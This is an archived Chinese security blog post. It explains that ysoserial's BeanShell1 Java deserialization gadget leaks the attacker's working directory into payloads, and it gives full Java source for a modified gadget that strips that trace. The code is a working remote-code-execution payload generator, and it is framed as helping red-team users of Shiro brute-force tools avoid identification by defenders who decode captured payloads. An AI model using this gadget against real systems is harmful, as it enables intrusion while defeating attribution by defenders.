---
title: 有一个gadget正在泄露你的ID
author: c0ny1
blog_name: 回忆飘如雪
blog_url: https://gv7.me/
source_url: https://gv7.me/articles/2021/a-gadget-is-secretly-leaking-your-id
published_at: '2021-08-25'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- 安全开发
summary: 0x01 背景在Java反序列化漏洞炙手可热的当下，许多自动化工具都在使用ysoserial的gadget。而这些gadget当中，有一个gadget正在偷偷泄露你的id — BeanShell1 这意味着经常使用shiro批量爆破gadget工具的小伙伴，蓝队同学可能解密下paylaod就能得到你的id了。
  0x02...
license: 版权归原作者所有
content_hash: sha256:2fc2d386d7709125592fe61ebd9190b91cf8bbeb4eb464f39a4b26d8bf9aec40
---

> **原文标题**：有一个gadget正在泄露你的ID
> **作者 / 博客**：c0ny1（[回忆飘如雪](https://gv7.me/)）
> **原文链接**：<https://gv7.me/articles/2021/a-gadget-is-secretly-leaking-your-id>
> **发布日期**：2021-08-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x01 背景

在Java反序列化漏洞炙手可热的当下，许多自动化工具都在使用ysoserial的gadget。而这些gadget当中，有一个gadget正在偷偷泄露你的id — `BeanShell1`

![BeanShell1泄露当前运行路径](./images/01.webp)

这意味着经常使用shiro批量爆破gadget工具的小伙伴，蓝队同学可能解密下paylaod就能得到你的id了。

## 0x02 定位信息泄露属性

通过使用[java-object-searcher](https://github.com/c0ny1/java-object-searcher)搜索，找到敏感信息存储在`bsh.NameSpace`类的`variables`属性中。

![存储当前运行路径的属性](./images/02.webp)

通过阅读该类代码，发现只有`setTypedVariable`方法对`variables`进行`put`操作，在该处下断点。

重新调式，看到`当前运行路径`被put进来后，顺着调用堆栈往上分析。发现`BeanShell1`在`Interpreter`对象初始化时，调用`bsh.Interpreter#initRootSystemObject`设置了`bsh.cwd`值为`当前运行路径`，最终它被保存到了序列化数据中。

![获取当前运行路径](./images/03.webp)

## 0x03 构造干净的BeanShell1

既然`Interpreter`对象通过`setu`方法存储了敏感信息，那么我们同样可以调用该方法将敏感信息覆盖掉，防止信息泄露。

所以要构造一个干净的BeanShell1 gadget，只需要在`Interpreter`对象创建后反射调用`setu`方法覆盖`bsh.cwd`值为`.`(第13-15行代码)即可。

```java
@SuppressWarnings({ "rawtypes", "unchecked" })
@Dependencies({ "org.beanshell:bsh:2.0b5" })
@Authors({Authors.PWNTESTER, Authors.CSCHNEIDER4711})
public class BeanShell1 extends PayloadRunner implements ObjectPayload<PriorityQueue> {

    public PriorityQueue getObject(String command) throws Exception {
        // BeanShell payload
        String payload = BeanShellUtil.getPayload(command);

        // Create Interpreter
        Interpreter i = new Interpreter();
        /***** 覆盖bsh.cwd,清空user.dir，防止信息泄露 *****/
        Method setu = i.getClass().getDeclaredMethod("setu",new Class[]{String.class,Object.class});
    	setu.setAccessible(true);
    	setu.invoke(i,new Object[]{"bsh.cwd","."});
    	/***********************************************/

        // Evaluate payload
        i.eval(payload);

        // Create InvocationHandler
        XThis xt = new XThis(i.getNameSpace(), i);
        InvocationHandler handler = (InvocationHandler) Reflections.getField(xt.getClass(), "invocationHandler").get(xt);

        // Create Comparator Proxy
        Comparator comparator = (Comparator) Proxy.newProxyInstance(Comparator.class.getClassLoader(), new Class<?>[]{Comparator.class}, handler);

        // Prepare Trigger Gadget (will call Comparator.compare() during deserialization)
        final PriorityQueue<Object> priorityQueue = new PriorityQueue<Object>(2, comparator);
        Object[] queue = new Object[] {1,1};
        Reflections.setFieldValue(priorityQueue, "queue", queue);
        Reflections.setFieldValue(priorityQueue, "size", 2);

        return priorityQueue;
    }

}
```

目前已经给`ysoserial`项目[pr](https://github.com/frohoff/ysoserial/pull/169)，等待官方修复。当然大家也可以使用我二次开发的[ysoserial-for-woopecker](https://github.com/woodpecker-framework/ysoserial-for-woodpecker)。

![给官方提的pr](./images/04.webp)
